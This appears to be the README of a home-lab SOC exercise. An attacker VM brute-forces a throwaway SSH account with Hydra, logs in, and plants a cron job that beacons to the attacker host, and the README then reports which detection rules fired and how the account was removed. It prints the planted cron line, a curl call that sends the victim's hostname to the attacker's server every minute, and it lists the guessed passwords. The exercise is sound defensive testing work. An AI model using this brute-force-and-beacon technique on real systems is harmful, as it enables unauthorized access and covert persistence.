# Scenario 5: password guessing that succeeds, then cron persistence with a beacon

Run on 2026-12-11/12 (UTC). Write-up: [docs/m7-scenarios.md](../../docs/m7-scenarios.md#scenario-5-password-guessing-that-succeeds-then-cron-persistence-with-a-beacon). Playbook: [playbooks/account-compromise-cron-persistence.md](../../playbooks/account-compromise-cron-persistence.md).

The attacker on Kali (192.168.56.40, MISP test indicator event 438) guesses passwords for a weak account on aegis-victim, logs in with the right one, and plants a user crontab that sends an HTTP beacon to Kali every minute (MITRE T1110, T1078, T1053.003, T1071.001). The account, `deploy`, is a throwaway created for the run; it stands in for a forgotten service account with a weak password.

## The two scripts

| Script | Runs on | sha256 | What it does |
|---|---|---|---|
| [`attack-cron-persistence.sh`](attack-cron-persistence.sh) | Kali, as `kali` | `93060fa1d69541ceec2549aa3becc57e6e88b8053d5050b5d817799d77b5f7a2` | Starts a small web server on 192.168.56.40:8080 that answers `GET /beacon` (the attacker's "C2"); Hydra makes 12 wrong guesses for `deploy`; then `ssh` with password authentication only, where **you type the real password at ssh's own prompt** (it is never stored in a file, the repo or the shell history); one non-interactive command checks the hostname and appends the beacon line to the user's crontab; waits for 2 check-ins (at most 180 s) and stops the server |
| [`remove-cron-persistence.sh`](remove-cron-persistence.sh) | aegis-victim, with `sudo` | `ab223cbacde14135d249744d453826f3814ff82c4076ef0221ed2b625db67869` | After Velociraptor has collected the evidence: guards (host, root, `deploy` has UID 1001, **the crontab is byte-for-byte the collected copy**), state before, archive of the crontab and home folder to `/root/deploy-account-<UTC>.tar.gz`, then lock and expire, `crontab -r`, end the account's processes, `userdel -r`, state after |

The planted line:

```
* * * * * curl -s -m 5 -o /dev/null "http://192.168.56.40:8080/beacon?h=$(hostname)"
```

Guards of the attack script, each stops it before anything is sent:

| Guard | Check |
|---|---|
| Right machine | hostname `kali` |
| Clock synced to the lab time server | `NTPSynchronized=yes` |
| NAT adapter unplugged | `eth0` has no carrier |
| The server's address | 192.168.56.40 is on `eth1` and port 8080 is free |
| Target | 192.168.56.30 answers ARP with aegis-victim's MAC `08:00:27:63:54:bf` |
| Remote side | the planted command checks it runs on `aegis-victim` before changing anything |

If a guess ever works, the script hides the found password in Hydra's output, so the terminal and screenshots stay clean.

## How to run it

Before it: Wazuh-SOC with rule 100209 (`misp_ioc_rules.xml`) and step 0's persistence rules; the victim with real-time monitoring of the cron folders ([excerpt](../../lab-vms/aegis-victim/ossec.conf-syscheck-persistence.excerpt.txt)) and Suricata writing `eve.json`; soc-tools off; NAT cables of Kali and the victim unplugged (`VBoxManage modifyvm <vm> --cable-connected1 off` while the VM is off).

1. On the victim, as `labadmin`: `sudo useradd -m -s /bin/bash -c "Mini SOC scenario 5 throwaway" deploy`, then, **on a line by itself**, `sudo passwd deploy` with a simple password used nowhere else and **not** one of the 12 guesses (`123456 password deploy deploy123 admin qwerty letmein changeme P@ssw0rd welcome Passw0rd! ubuntu`). This raises 100300 (setup, keep it out of the replay window).
2. On the laptop: `scp scenarios/5-cron-persistence/attack-cron-persistence.sh kali@192.168.56.40:~/`
3. On Kali, once `timedatectl` shows `System clock synchronized: yes`:

   ```bash
   echo "93060fa1d69541ceec2549aa3becc57e6e88b8053d5050b5d817799d77b5f7a2  attack-cron-persistence.sh" | sha256sum -c - && bash attack-cron-persistence.sh
   ```

4. As soon as it prints `SERVER END`, shut Kali down (`Stop-LabVM`). With Kali gone, the beacons stop reaching the wire once the victim's ARP entry expires (about a minute).
5. Wait about 5 minutes, then hunt (`alert-archive-grep.py`, anchored on the time, matching `192\.168\.56\.40|deploy`).
6. Phase 2: replay, approve the block, collect with Velociraptor, then on the victim:

   ```bash
   echo "ab223cbacde14135d249744d453826f3814ff82c4076ef0221ed2b625db67869  /tmp/remove-cron-persistence.sh" | sha256sum -c - && sudo bash /tmp/remove-cron-persistence.sh
   ```

   The script's crontab hash is the one collected on 2026-12-12 (the file's second line holds its install time, so a new run plants a crontab with another hash): set `CRON_SHA256` to the hash Velociraptor collected before running it again.

## Result of the 2026-12-11/12 run

Kali's clock: server start 23:46:50.689Z; guessing 23:46:50.691Z–23:47:00.550Z (12 tries, 0 valid); login start 23:47:00.552Z. Victim's clock: **logged in as `deploy` 23:47:12.561 (auth.log), cron planted 23:47:13.059**. Beacons answered by Kali at 23:48:00 and 23:49:02; server end 23:49:04.709Z. The job ran 23 times until it was removed at 00:50:46.781.

## Expected detections (measured)

| Rule | Level | Count | When | What |
|---|---|---|---|---|
| 100200 | 10 | 6 | from +2.4 s | Suricata `ssh` records from the MISP-listed IP (Hydra's connections and the login) |
| 100202 | 12 | 3 | +2.4 s to +6 s | MISP IOC + `GPL ICMP PING *NIX` (the guard ping), `ET SCAN Potential SSH Scan`, `ET SCAN LibSSH Based Frequent SSH Connections` |
| **5763** | 10 | 1 | +8.1 s | sshd brute force (on the 8th failure) |
| 2502 | 10 | 4 | +12 s | `PAM 2 more authentication failures` |
| **40112** | **12** | 1 | **0.24 s after the login** | Multiple authentication failures followed by a success (100209 would name a single correct login instead) |
| **100312** | **10** | 1 | **0.05 s after `crontab`** | `/var/spool/cron/crontabs/deploy` added (no diff for a new file) |
| 100202 + 100201 | 12 + 10 | 2 per beacon | 1–2 s | `ET HUNTING curl User-Agent to Dotted Quad` and the `http` record to the MISP-listed IP |
| 100201 | 10 | 3 | about +4–6 min | Beacon SYNs with no answer after Kali went down, written at the TCP timeout |
| **Total at level 10+ (IRIS alerts and Shuffle runs)** | | **23** | | Two block offers (the second one from the late flows: answer Stop) |

The removal adds 100312 (*deleted*) and 100301 (account deleted) at level 10, and two 2501 (`cron … Authentication failure`, level 5) when cron tries to run the job for the locked account.
